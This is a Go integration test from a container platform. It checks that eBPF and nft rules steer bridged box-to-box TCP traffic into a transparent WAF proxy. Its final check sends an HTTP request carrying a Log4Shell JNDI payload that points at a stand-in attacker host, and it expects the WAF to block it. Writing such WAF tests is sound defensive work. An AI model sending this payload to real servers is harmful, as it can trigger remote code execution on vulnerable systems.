//go:build ebpf_load

// Go/no-go for the in-host WAF path (#4062, slice S7 of #662): can a TCP
// connection between two boxes on the SAME Linux bridge be delivered to a local
// transparent listener on the host, with its original destination intact?
//
// The bridge would switch such a frame straight to the peer by MAC, so the
// diversion has three parts: a mark bit, a destination MAC rewrite to the
// bridge's own address, and an nft TPROXY rule (plus fwmark rule and local route)
// that only matches the mark.
//
// Topology, all on a throwaway CI runner:
//
//	client box (netns) -- veth --+
//	                             +-- bridge (host netns, gateway address)
//	server box (netns) -- veth --+
//
// Both box veths also carry the real netpolicy programs under an ENFORCE,
// same-tenant policy, so the steer mark has to coexist with the SEEN/VALIDATED
// bits and the proxy's re-originated connection has to get past the server box's
// hooks. The listener and forwarder are internal/waf's own.
//
// Every mechanism runs with bridge netfilter both off and on
// (net.bridge.bridge-nf-call-iptables): a host running Docker has it on.
//
// RESULT, the same on the two kernel lines CI runs (6.8 and 7.0):
//
//	mechanism                                netfilter off / on
//	TC rewrite + redirect to bridge ingress  delivered / delivered      (GO)
//	TC rewrite, bridge passes the frame up   delivered / NOT delivered  (design's primary)
//	nft bridge-family rewrite                delivered / NOT delivered  (design's fallback)
//
// The two "NOT delivered" cells are asserted as such, so the reason for not using
// those mechanisms stays checked. If one of those tests starts failing, the
// kernel's behaviour changed: revisit the choice.
//
// Not covered here: with a redirect the frame never enters the bridge port, so
// the bridge does not learn the sender's address from it. And a redirect ends the
// TCX chain, so the product has to steer from inside netpolicy_ingress (after its
// verdict), not from a second program as this test does.
//
// Nothing here is product wiring.
package netbpf

import (
	"context"
	"crypto/sha256"
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/cilium/ebpf"
	"github.com/cilium/ebpf/link"

	"github.com/footprintai/containarium/internal/netpolicy"
	"github.com/footprintai/containarium/internal/waf"
	pb "github.com/footprintai/containarium/pkg/pb/containarium/v1"
)

const (
	wafBridge     = "wafs-br0"
	wafClientVeth = "wafs-ch"
	wafClientPeer = "wafs-cp"
	wafServerVeth = "wafs-sh"
	wafServerPeer = "wafs-sp"
	wafClientNS   = "wafs-client"
	wafServerNS   = "wafs-server"

	wafGatewayIP = "10.250.130.1"
	wafClientIP  = "10.250.130.2"
	wafServerIP  = "10.250.130.3"

	wafFlaggedPort   = 8680
	wafUnflaggedPort = 8681
	wafProxyPort     = 15001

	wafMarkHex = "0x20000000"
	// The steer bit together with netpolicy's SEEN and VALIDATED.
	wafAllMarksHex = "0xe0000000"
	wafRouteTable  = "662"
	wafNftTable    = "wafsteer_test"
	wafTenant      = uint32(7)

	wafPayloadLen = 1 << 20 // many segments each way, not just a handshake

	wafSteerSource = "testdata/waf_steer.bpf.c"
)

// wafMechanism is how a flagged frame is diverted off the bridge.
type wafMechanism int

const (
	// The design's primary: the TC program marks, rewrites the MAC and sets the
	// packet type; the bridge passes the frame up.
	wafTCBridgePassUp wafMechanism = iota
	// The design's fallback: nft bridge-family rules do the same rewrite.
	wafNftBridge
	// The TC program marks, rewrites the MAC and redirects the frame to the
	// bridge device's ingress.
	wafTCRedirect
)

// The GO mechanism: delivered whatever the bridge netfilter setting.
func TestWAFSteer_Redirect_BridgeNetfilterOff(t *testing.T) {
	runWAFSteer(t, wafTCRedirect, false, true)
}

func TestWAFSteer_Redirect_BridgeNetfilterOn(t *testing.T) {
	runWAFSteer(t, wafTCRedirect, true, true)
}

// The design's primary and fallback work only without bridge netfilter.
func TestWAFSteer_BridgePassUp_BridgeNetfilterOff(t *testing.T) {
	runWAFSteer(t, wafTCBridgePassUp, false, true)
}

func TestWAFSteer_BridgePassUp_BridgeNetfilterOn_NotDelivered(t *testing.T) {
	runWAFSteer(t, wafTCBridgePassUp, true, false)
}

func TestWAFSteer_NftBridgeFallback_BridgeNetfilterOff(t *testing.T) {
	runWAFSteer(t, wafNftBridge, false, true)
}

func TestWAFSteer_NftBridgeFallback_BridgeNetfilterOn_NotDelivered(t *testing.T) {
	runWAFSteer(t, wafNftBridge, true, false)
}

// wafCmd runs a command and fails the test if it does not succeed.
func wafCmd(t *testing.T, args ...string) string {
	t.Helper()
	out, err := exec.Command(args[0], args[1:]...).CombinedOutput() // #nosec G204 -- fixed argv from this file
	if err != nil {
		t.Fatalf("%v: %v\n%s", args, err, out)
	}
	return string(out)
}

func wafBestEffort(args ...string) {
	_ = exec.Command(args[0], args[1:]...).Run() // #nosec G204 -- fixed argv from this file
}

func wafNft(t *testing.T, ruleset string) {
	t.Helper()
	cmd := exec.Command("nft", "-f", "-")
	cmd.Stdin = strings.NewReader(ruleset)
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("nft -f: %v\n%s\nruleset:\n%s", err, out, ruleset)
	}
}

var wafCounterRE = regexp.MustCompile(`counter packets (\d+)`)

// wafNftPackets returns the packet count of the single counter in a chain.
func wafNftPackets(t *testing.T, family, table, chain string) uint64 {
	t.Helper()
	out := wafCmd(t, "nft", "list", "chain", family, table, chain)
	m := wafCounterRE.FindStringSubmatch(out)
	if m == nil {
		t.Fatalf("no counter in chain %s %s %s:\n%s", family, table, chain, out)
	}
	n, err := strconv.ParseUint(m[1], 10, 64)
	if err != nil {
		t.Fatalf("parse counter %q: %v", m[1], err)
	}
	return n
}

func wafTeardown() {
	wafBestEffort("ip", "netns", "delete", wafClientNS)
	wafBestEffort("ip", "netns", "delete", wafServerNS)
	wafBestEffort("ip", "link", "delete", wafClientVeth)
	wafBestEffort("ip", "link", "delete", wafServerVeth)
	wafBestEffort("ip", "link", "delete", wafBridge)
	wafBestEffort("nft", "delete", "table", "ip", wafNftTable)
	wafBestEffort("nft", "delete", "table", "bridge", wafNftTable)
	wafBestEffort("ip", "rule", "del", "fwmark", wafMarkHex+"/"+wafMarkHex, "lookup", wafRouteTable)
	wafBestEffort("ip", "route", "flush", "table", wafRouteTable)
	wafBestEffort("iptables", "-D", "FORWARD", "-i", wafBridge, "-o", wafBridge, "-j", "ACCEPT")
}

// setupWAFTopology builds the bridge, the two boxes and the static TPROXY
// plumbing (the part the daemon would reconcile once, with nothing per tenant).
func setupWAFTopology(t *testing.T, bridgeNetfilter bool) {
	t.Helper()
	wafTeardown()
	t.Cleanup(wafTeardown)

	for _, mod := range []string{"br_netfilter", "nft_tproxy"} {
		wafCmd(t, "modprobe", mod)
	}
	const sysctlPath = "/proc/sys/net/bridge/bridge-nf-call-iptables"
	prev, err := os.ReadFile(sysctlPath)
	if err != nil {
		t.Fatalf("read %s: %v", sysctlPath, err)
	}
	t.Cleanup(func() { _ = os.WriteFile(sysctlPath, prev, 0o644) }) // #nosec G306 -- procfs
	want := "0"
	if bridgeNetfilter {
		want = "1"
	}
	if err := os.WriteFile(sysctlPath, []byte(want), 0o644); err != nil { // #nosec G306 -- procfs
		t.Fatalf("write %s: %v", sysctlPath, err)
	}

	wafCmd(t, "ip", "link", "add", wafBridge, "type", "bridge")
	wafCmd(t, "ip", "addr", "add", wafGatewayIP+"/24", "dev", wafBridge)
	wafCmd(t, "ip", "link", "set", wafBridge, "up")
	for _, box := range []struct{ ns, host, peer, ip string }{
		{wafClientNS, wafClientVeth, wafClientPeer, wafClientIP},
		{wafServerNS, wafServerVeth, wafServerPeer, wafServerIP},
	} {
		wafCmd(t, "ip", "netns", "add", box.ns)
		wafCmd(t, "ip", "link", "add", box.host, "type", "veth", "peer", "name", box.peer)
		wafCmd(t, "ip", "link", "set", box.peer, "netns", box.ns)
		wafCmd(t, "ip", "link", "set", box.host, "master", wafBridge)
		wafCmd(t, "ip", "link", "set", box.host, "up")
		wafCmd(t, "ip", "netns", "exec", box.ns, "ip", "link", "set", "lo", "up")
		wafCmd(t, "ip", "netns", "exec", box.ns, "ip", "addr", "add", box.ip+"/24", "dev", box.peer)
		wafCmd(t, "ip", "netns", "exec", box.ns, "ip", "link", "set", box.peer, "up")
		wafCmd(t, "ip", "netns", "exec", box.ns, "ip", "route", "add", "default", "via", wafGatewayIP)
	}
	// With bridge netfilter on, bridged frames traverse the FORWARD chain, whose
	// policy on a runner with Docker is DROP. A real bridge manager (Incus)
	// accepts its own bridge; so does this.
	wafCmd(t, "iptables", "-I", "FORWARD", "-i", wafBridge, "-o", wafBridge, "-j", "ACCEPT")

	wafCmd(t, "ip", "rule", "add", "fwmark", wafMarkHex+"/"+wafMarkHex, "lookup", wafRouteTable)
	wafCmd(t, "ip", "route", "add", "local", "0.0.0.0/0", "dev", "lo", "table", wafRouteTable)

	// divert: the one static tproxy rule, matching only the mark bit.
	// delivered: counts packets reaching IP input with the steer bit AND
	// netpolicy's two bits.
	// seen_unflagged: counts the box-to-box packets of the unflagged port that
	// reach the IP prerouting hook, which proves the bridge netfilter setting
	// took effect.
	wafNft(t, fmt.Sprintf(`table ip %[1]s {
  chain divert {
    type filter hook prerouting priority mangle; policy accept;
    meta mark & %[2]s == %[2]s meta l4proto tcp counter tproxy to :%[3]d accept
  }
  chain delivered {
    type filter hook input priority filter; policy accept;
    meta mark %[7]s counter
  }
  chain seen_unflagged {
    type filter hook prerouting priority -149; policy accept;
    ip saddr %[4]s ip daddr %[5]s tcp dport %[6]d counter
  }
}
`, wafNftTable, wafMarkHex, wafProxyPort, wafClientIP, wafServerIP, wafUnflaggedPort, wafAllMarksHex))
}

// wafAttachNetpolicy puts the real netpolicy programs on both box veths, as the
// daemon would for two boxes of one tenant that may talk to each other.
func wafAttachNetpolicy(t *testing.T) {
	t.Helper()
	loader, err := Load(ebpfLoadObjPath)
	if err != nil {
		t.Fatalf("Load: %v", err)
	}
	t.Cleanup(func() { _ = loader.Close() })

	c, err := netpolicy.Compile(&pb.NetworkPolicy{
		Tenant:           "waf-steer",
		AllowIntraTenant: true,
		Mode:             pb.NetworkPolicyMode_NETWORK_POLICY_MODE_ENFORCE,
	})
	if err != nil {
		t.Fatalf("Compile: %v", err)
	}
	for _, box := range []struct{ veth, ip string }{
		{wafClientVeth, wafClientIP},
		{wafServerVeth, wafServerIP},
	} {
		ifindex, err := VethIndex(box.veth)
		if err != nil {
			t.Fatalf("VethIndex(%q): %v", box.veth, err)
		}
		var addr [4]byte
		copy(addr[:], net.ParseIP(box.ip).To4())
		cfg := CompileConfig(wafTenant, c)
		cfg.BoxIP = addr
		if err := loader.SetVethPolicy(ifindex, cfg); err != nil {
			t.Fatalf("SetVethPolicy(%s): %v", box.veth, err)
		}
		if err := loader.SetIPTenant(addr, wafTenant); err != nil {
			t.Fatalf("SetIPTenant(%s): %v", box.ip, err)
		}
		if err := loader.AttachVeth(ifindex); err != nil {
			t.Fatalf("AttachVeth(%s): %v", box.veth, err)
		}
		if err := loader.AttachVethEgress(ifindex); err != nil {
			t.Fatalf("AttachVethEgress(%s): %v", box.veth, err)
		}
	}
}

// wafSteering turns the flag for the flagged port on, and counts diverted packets.
type wafSteering struct {
	enable   func()
	diverted func() uint64
}

type wafSteerKey struct {
	Daddr [4]byte
	Dport [2]byte
	Pad   uint16
}

type wafSteerCfg struct {
	BridgeMAC     [6]byte
	Pad           uint16
	BridgeIfindex uint32
	Redirect      uint32
}

// installWAFTCSteer compiles the test-only classifier and attaches it ahead of
// the netpolicy program on the client's veth. No flag is set yet.
func installWAFTCSteer(t *testing.T, br *net.Interface, redirect bool) wafSteering {
	t.Helper()
	obj := filepath.Join(t.TempDir(), "waf_steer.bpf.o")
	arch := strings.TrimSpace(wafCmd(t, "uname", "-m"))
	wafCmd(t, "clang", "-O2", "-g", "-Wall", "-Werror", "-target", "bpfel",
		"-I/usr/include/"+arch+"-linux-gnu", "-c", wafSteerSource, "-o", obj)
	coll, err := ebpf.LoadCollection(obj)
	if err != nil {
		t.Fatalf("load %s: %v", wafSteerSource, err)
	}
	t.Cleanup(coll.Close)

	cfg := wafSteerCfg{BridgeIfindex: uint32(br.Index)} // #nosec G115 -- ifindex is a small positive int
	copy(cfg.BridgeMAC[:], br.HardwareAddr)
	if redirect {
		cfg.Redirect = 1
	}
	if err := coll.Maps["waf_steer_cfg"].Put(uint32(0), cfg); err != nil {
		t.Fatalf("write waf_steer_cfg: %v", err)
	}

	ifindex, err := VethIndex(wafClientVeth)
	if err != nil {
		t.Fatalf("VethIndex(%q): %v", wafClientVeth, err)
	}
	lnk, err := link.AttachTCX(link.TCXOptions{
		Interface: ifindex,
		Program:   coll.Programs["waf_steer_ingress"],
		Attach:    ebpf.AttachTCXIngress,
		Anchor:    link.Head(),
	})
	if err != nil {
		t.Fatalf("attach waf_steer: %v", err)
	}
	t.Cleanup(func() { _ = lnk.Close() })

	return wafSteering{
		enable: func() {
			var key wafSteerKey
			copy(key.Daddr[:], net.ParseIP(wafServerIP).To4())
			binary.BigEndian.PutUint16(key.Dport[:], wafFlaggedPort)
			if err := coll.Maps["waf_steer"].Put(key, uint8(1)); err != nil {
				t.Fatalf("flag port: %v", err)
			}
		},
		diverted: func() uint64 {
			var n uint64
			if err := coll.Maps["waf_steer_count"].Lookup(uint32(0), &n); err != nil {
				t.Fatalf("read waf_steer_count: %v", err)
			}
			return n
		},
	}
}

// installWAFNftSteer is the design's fallback: the same mark and MAC rewrite as
// nft bridge-family rules. The chain is empty until enable.
func installWAFNftSteer(t *testing.T, br *net.Interface) wafSteering {
	t.Helper()
	wafNft(t, fmt.Sprintf(`table bridge %s {
  chain prerouting {
    type filter hook prerouting priority dstnat; policy accept;
  }
}
`, wafNftTable))
	enabled := false
	return wafSteering{
		enable: func() {
			enabled = true
			wafNft(t, fmt.Sprintf("add rule bridge %s prerouting iifname %q ip saddr %s ip daddr %s tcp dport %d "+
				"counter meta mark set meta mark | %s ether daddr set %s meta pkttype set host\n",
				wafNftTable, wafClientVeth, wafClientIP, wafServerIP, wafFlaggedPort, wafMarkHex, br.HardwareAddr))
		},
		diverted: func() uint64 {
			if !enabled {
				return 0
			}
			return wafNftPackets(t, "bridge", wafNftTable, "prerouting")
		},
	}
}

// wafServerScript is the real server in the server box: on each connection it
// reads to EOF and answers with the peer address it saw and the payload digest.
const wafServerScript = `
import hashlib, socket, sys, threading
def serve(sock):
    while True:
        c, peer = sock.accept()
        h, n = hashlib.sha256(), 0
        while True:
            b = c.recv(65536)
            if not b:
                break
            h.update(b)
            n += len(b)
        c.sendall(("peer=%s len=%d sha=%s\n" % (peer[0], n, h.hexdigest())).encode())
        c.close()
socks = []
for port in sys.argv[2:]:
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((sys.argv[1], int(port)))
    s.listen(8)
    socks.append(s)
for s in socks:
    threading.Thread(target=serve, args=(s,), daemon=True).start()
print("ready", flush=True)
threading.Event().wait()
`

const wafClientScript = `
import socket, sys
c = socket.create_connection((sys.argv[1], int(sys.argv[2])), timeout=5)
c.sendall(b"w" * int(sys.argv[3]))
c.shutdown(socket.SHUT_WR)
out = b""
while True:
    b = c.recv(4096)
    if not b:
        break
    out += b
print(out.decode(), end="")
`

func startWAFServer(t *testing.T) {
	t.Helper()
	srv := exec.Command("ip", "netns", "exec", wafServerNS, "python3", "-c", wafServerScript, // #nosec G204 -- fixed argv, constant script
		wafServerIP, strconv.Itoa(wafFlaggedPort), strconv.Itoa(wafUnflaggedPort))
	stdout, err := srv.StdoutPipe()
	if err != nil {
		t.Fatalf("server stdout: %v", err)
	}
	srv.Stderr = os.Stderr
	if err := srv.Start(); err != nil {
		t.Fatalf("start server: %v", err)
	}
	t.Cleanup(func() { _ = srv.Process.Kill(); _ = srv.Wait() })
	buf := make([]byte, 6)
	if _, err := io.ReadFull(stdout, buf); err != nil || string(buf) != "ready\n" {
		t.Fatalf("server did not become ready: %q %v", buf, err)
	}
}

// wafExchange connects from the client box to server:port and returns what the
// server said.
func wafExchange(port int) (string, error) {
	ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()
	out, err := exec.CommandContext(ctx, "ip", "netns", "exec", wafClientNS, "python3", "-c", wafClientScript, // #nosec G204 -- fixed argv, constant script
		wafServerIP, strconv.Itoa(port), strconv.Itoa(wafPayloadLen)).CombinedOutput()
	if err != nil {
		lines := strings.Split(strings.TrimSpace(string(out)), "\n")
		return "", fmt.Errorf("%w: %s", err, lines[len(lines)-1])
	}
	return strings.TrimSpace(string(out)), nil
}

func wafWantReply(peer string) string {
	sum := sha256.Sum256([]byte(strings.Repeat("w", wafPayloadLen)))
	return fmt.Sprintf("peer=%s len=%d sha=%x", peer, wafPayloadLen, sum)
}

// wafAccept is one connection the transparent listener accepted.
type wafAccept struct {
	remoteIP string
	local    string
}

// wafRecorder records every accept on the real transparent listener.
type wafRecorder struct {
	net.Listener
	mu      sync.Mutex
	accepts []wafAccept
	proxy   *waf.Server
}

func (r *wafRecorder) Accept() (net.Conn, error) {
	c, err := r.Listener.Accept()
	if err != nil {
		return nil, err
	}
	host, _, _ := net.SplitHostPort(c.RemoteAddr().String())
	r.mu.Lock()
	r.accepts = append(r.accepts, wafAccept{remoteIP: host, local: c.LocalAddr().String()})
	r.mu.Unlock()
	return c, nil
}

func (r *wafRecorder) seen() []wafAccept {
	r.mu.Lock()
	defer r.mu.Unlock()
	return append([]wafAccept(nil), r.accepts...)
}

func startWAFProxy(t *testing.T) *wafRecorder {
	t.Helper()
	ln, err := waf.NewTransparentListener(fmt.Sprintf(":%d", wafProxyPort))
	if err != nil {
		t.Fatalf("NewTransparentListener: %v", err)
	}
	set, err := waf.NewSteerSet(&pb.WafSteerSet{HostArmed: true, Tenants: []*pb.WafSteerTenant{{
		Policy: &pb.TenantWafPolicy{
			Tenant:           "waf-steer",
			Mode:             pb.WafMode_WAF_MODE_BLOCK,
			IntraTenantPorts: []uint32{wafFlaggedPort},
		},
		Addresses: []string{wafClientIP, wafServerIP},
	}}})
	if err != nil {
		t.Fatalf("NewSteerSet: %v", err)
	}
	rec := &wafRecorder{Listener: ln, proxy: &waf.Server{}}
	if err := rec.proxy.SetSteerSet(set); err != nil {
		t.Fatalf("SetSteerSet: %v", err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan error, 1)
	go func() { done <- rec.proxy.Serve(ctx, rec) }()
	t.Cleanup(func() {
		cancel()
		if err := <-done; err != nil {
			t.Errorf("proxy Serve: %v", err)
		}
	})
	return rec
}

func wafDiagnostics(t *testing.T) {
	for _, args := range [][]string{
		{"uname", "-r"},
		{"nft", "list", "ruleset"},
		{"ip", "rule", "show"},
		{"ip", "route", "show", "table", wafRouteTable},
		{"ip", "-d", "link", "show", wafBridge},
		{"bridge", "fdb", "show", "br", wafBridge},
		{"ss", "-tan"},
	} {
		out, err := exec.Command(args[0], args[1:]...).CombinedOutput() // #nosec G204 -- fixed argv
		t.Logf("$ %s (err=%v)\n%s", strings.Join(args, " "), err, out)
	}
}

// runWAFSteer runs the negative control, then flags one port. wantDelivered says
// whether the flagged connection is expected to reach the transparent listener.
func runWAFSteer(t *testing.T, mech wafMechanism, bridgeNetfilter, wantDelivered bool) {
	setupWAFTopology(t, bridgeNetfilter)
	wafAttachNetpolicy(t)
	br, err := net.InterfaceByName(wafBridge)
	if err != nil {
		t.Fatalf("bridge: %v", err)
	}
	var steer wafSteering
	switch mech {
	case wafTCBridgePassUp:
		steer = installWAFTCSteer(t, br, false)
	case wafTCRedirect:
		steer = installWAFTCSteer(t, br, true)
	case wafNftBridge:
		steer = installWAFNftSteer(t, br)
	}
	startWAFServer(t)
	proxy := startWAFProxy(t)
	t.Cleanup(func() {
		if t.Failed() {
			wafDiagnostics(t)
		}
	})

	direct := func(phase string, port int) {
		t.Helper()
		got, err := wafExchange(port)
		if err != nil {
			t.Fatalf("%s: box -> box :%d failed: %v", phase, port, err)
		}
		if want := wafWantReply(wafClientIP); got != want {
			t.Fatalf("%s: server answered %q, want %q (direct, from the client box's own address)", phase, got, want)
		}
	}

	// Negative control: the whole diversion is installed but nothing is flagged.
	direct("nothing flagged", wafFlaggedPort)
	direct("nothing flagged", wafUnflaggedPort)
	if got := proxy.seen(); len(got) != 0 {
		t.Fatalf("nothing flagged: the proxy accepted %v", got)
	}
	if n := steer.diverted(); n != 0 {
		t.Fatalf("nothing flagged: %d packets diverted", n)
	}
	if n := wafNftPackets(t, "ip", wafNftTable, "divert"); n != 0 {
		t.Fatalf("nothing flagged: %d packets hit the tproxy rule", n)
	}
	viaIPHook := wafNftPackets(t, "ip", wafNftTable, "seen_unflagged")
	if (viaIPHook > 0) != bridgeNetfilter {
		t.Fatalf("bridge netfilter = %v, but %d bridged packets reached the IP prerouting hook", bridgeNetfilter, viaIPHook)
	}

	// Flag one port.
	steer.enable()
	got, err := wafExchange(wafFlaggedPort)
	tproxied := wafNftPackets(t, "ip", wafNftTable, "divert")
	diverted := steer.diverted()
	delivered := wafNftPackets(t, "ip", wafNftTable, "delivered")
	t.Logf("flagged: diverted=%d tproxy_rule_packets=%d ip_input_packets=%d proxy_accepts=%+v reply=%q err=%v",
		diverted, tproxied, delivered, proxy.seen(), got, err)
	if !wantDelivered {
		// The frame is diverted and matches the tproxy rule, yet the
		// connection never reaches the listener.
		if diverted == 0 || tproxied == 0 {
			t.Fatalf("flagged: diverted=%d tproxy_rule_packets=%d, want both > 0: the failure has to be after the tproxy rule", diverted, tproxied)
		}
		if err == nil {
			t.Fatalf("flagged: the connection succeeded (%q): this mechanism now works with bridge netfilter on, so revisit the choice", got)
		}
		if accepts := proxy.seen(); len(accepts) != 0 {
			t.Fatalf("flagged: proxy accepts = %+v, want none", accepts)
		}
		return
	}
	if err != nil {
		t.Fatalf("flagged: box -> box :%d failed: %v", wafFlaggedPort, err)
	}
	// The server saw the host's gateway address: it was the proxy that connected.
	if want := wafWantReply(wafGatewayIP); got != want {
		t.Fatalf("flagged: server answered %q, want %q (through the proxy)", got, want)
	}
	accepts := proxy.seen()
	want := wafAccept{remoteIP: wafClientIP, local: net.JoinHostPort(wafServerIP, strconv.Itoa(wafFlaggedPort))}
	if len(accepts) != 1 || accepts[0] != want {
		t.Fatalf("flagged: proxy accepts = %+v, want exactly [%+v] (client address and original destination)", accepts, want)
	}
	if diverted == 0 || tproxied == 0 || delivered == 0 {
		t.Fatalf("flagged: diverted=%d tproxy_rule_packets=%d ip_input_packets=%d, want all > 0", diverted, tproxied, delivered)
	}

	// Another port of the same server, while one port is flagged.
	diverted = steer.diverted() // the closing handshake may still have added some
	direct("other port while flagged", wafUnflaggedPort)
	if n := len(proxy.seen()); n != 1 {
		t.Fatalf("other port while flagged: proxy accepts went to %d, want 1", n)
	}
	if n := steer.diverted(); n != diverted {
		t.Fatalf("other port while flagged: diverted count moved %d -> %d", diverted, n)
	}

	// The payload above is not HTTP, so the proxy passed it through. An HTTP
	// request over the same steered path is inspected: the address and port it
	// is matched on come from the real transparent socket.
	out, err := exec.Command("ip", "netns", "exec", wafClientNS, "python3", "-c", wafAttackScript, // #nosec G204 -- fixed argv, constant script
		wafServerIP, strconv.Itoa(wafFlaggedPort)).CombinedOutput()
	if err != nil || !strings.HasPrefix(string(out), "HTTP/1.1 403") {
		t.Fatalf("steered Log4Shell request: %q %v, want a 403 from the proxy", out, err)
	}
	if s := proxy.proxy.Stats(); s.NonHTTPPassthrough != 1 || s.Blocked != 1 {
		t.Fatalf("proxy stats = %+v, want 1 non-HTTP passthrough and 1 block", s)
	}
}

const wafAttackScript = `
import socket, sys
c = socket.create_connection((sys.argv[1], int(sys.argv[2])), timeout=10)
c.sendall(b"GET / HTTP/1.1\r\nHost: app.example.com\r\nUser-Agent: t\r\nX-Api-Version: ${jndi:ldap://attacker.example.com/a}\r\n\r\n")
print(c.recv(4096).decode().split("\r\n")[0])
`
